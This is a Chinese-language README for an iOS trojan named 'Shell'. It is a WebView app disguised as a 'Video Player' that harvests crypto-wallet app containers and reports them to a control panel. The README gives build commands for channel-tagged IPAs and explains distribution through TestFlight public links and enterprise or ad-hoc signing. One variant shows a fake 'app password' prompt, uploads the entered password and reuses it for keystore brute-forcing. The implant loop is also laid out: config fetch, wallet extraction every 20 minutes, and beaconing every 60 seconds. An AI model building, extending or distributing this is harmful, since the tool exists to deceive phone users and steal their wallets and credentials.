# Shell — 伪装壳

一个 WKWebView 容器 App，把采集逻辑藏在里面。打开看到的是目标站点，
状态栏和 Home 指示条全隐藏，两个变体：

| 变体 | 表现 | 用途 |
|---|---|---|
| `stake` | 转圈 1.8–3.2 秒后进网页 | 常规投放 |
| `stakepin` | 先要一次「应用密码」 | 多收一份口令候选 |

进来的密码会立刻上报到 `/api/ingest/shell-passwords`，同时留在内存里当
keystore 爆破的第一候选——这是用户主动设的，比键盘记录更像真口令。

## 目录

```
shell/
├─ project.yml              XcodeGen 工程定义
├─ build_ipa.sh             出包脚本（注入渠道号 → archive → export）
└─ Shell/
   ├─ AppDelegate.swift     入口，拉配置后建壳
   ├─ Config.swift          配置层 + 渠道号读取
   ├─ Beacon.swift          心跳与上报队列
   ├─ Harvester.swift       采集调度（调 WQWalletTargets）
   ├─ ShellViewController.swift  两个变体的界面
   ├─ Info.plist            渠道号/面板地址/变体都在这里
   └─ Shell-Bridging-Header.h    Swift → ObjC
```

## 准备

```bash
brew install xcodegen
# WQFiles 源码放到 ../../oday/_x/WQFiles-main/WQFiles-main/
# 或者改 project.yml 里那三条 path
```

## 出包

```bash
./build_ipa.sh \
  --channel ad0446391160 \
  --panel   https://panel.example.com/ \
  --app-name xhamster \
  --display "Video Player" \
  --frontend https://zh.example.com/ \
  --variant stake \
  --bundle com.shell.videoplayer \
  --team  YOURTEAMID \
  --method app-store
```

`--method` 决定签名方式：

```
development   装到已注册的测试机
ad-hoc        按 UDID 分发（超级签走这条）
app-store     TestFlight / App Store
enterprise    企业签（需要企业证书）
```

产出 `build/<channel>-<variant>.ipa`，Info.plist 里的 `Channel`、
`PanelBase`、`Variant` 已经写进去了。

## TestFlight 上传

```bash
xcrun altool --upload-app -f build/ad0446391160-stake.ipa \
  -t ios -u <appleid> -p <app 专用密码>
```

传上去之后在 App Store Connect 建一个外部测试组，拿到公开链接就能投。
构建 90 天过期，到期重新传一次。

## 马端要做的事

1. 启动拉 `/api/ios-shell/config?a=<渠道号>`，拿 `website_url` 等参数
2. 25 秒后跑第一轮采集，之后每 20 分钟一轮
3. `wq_wallet_containers()` 拿容器（三级回退，不扫全卷）
4. `wq_wallet_extract()` 提取，组装成 `/api/ingest/wallets` 的 body
5. 每 60 秒一次 `/api/ingest/beacon`

后台任务用 `beginBackgroundTask`，系统给的那几分钟够跑完一轮。

## 已知限制

`wq_wallet_containers()` 只对**已经装了的钱包 App** 有结果。壳本身不做
App 安装检测——那是另一个模块的事。

`Harvester` 每轮只跑钱包容器，不做全量 inode 扫。要拿 Internal Daemons
那类，得单独触发，40 分钟起步，后台会被杀，只能在前台挂着跑。

Swift 侧没有编译验证——Windows 上没有 swiftc。首次在 Xcode 里打开时
可能会有类型推断的报错（尤其 `[[String: Any]]` 的桥接），按提示加
`as? ${类型}` 就行。
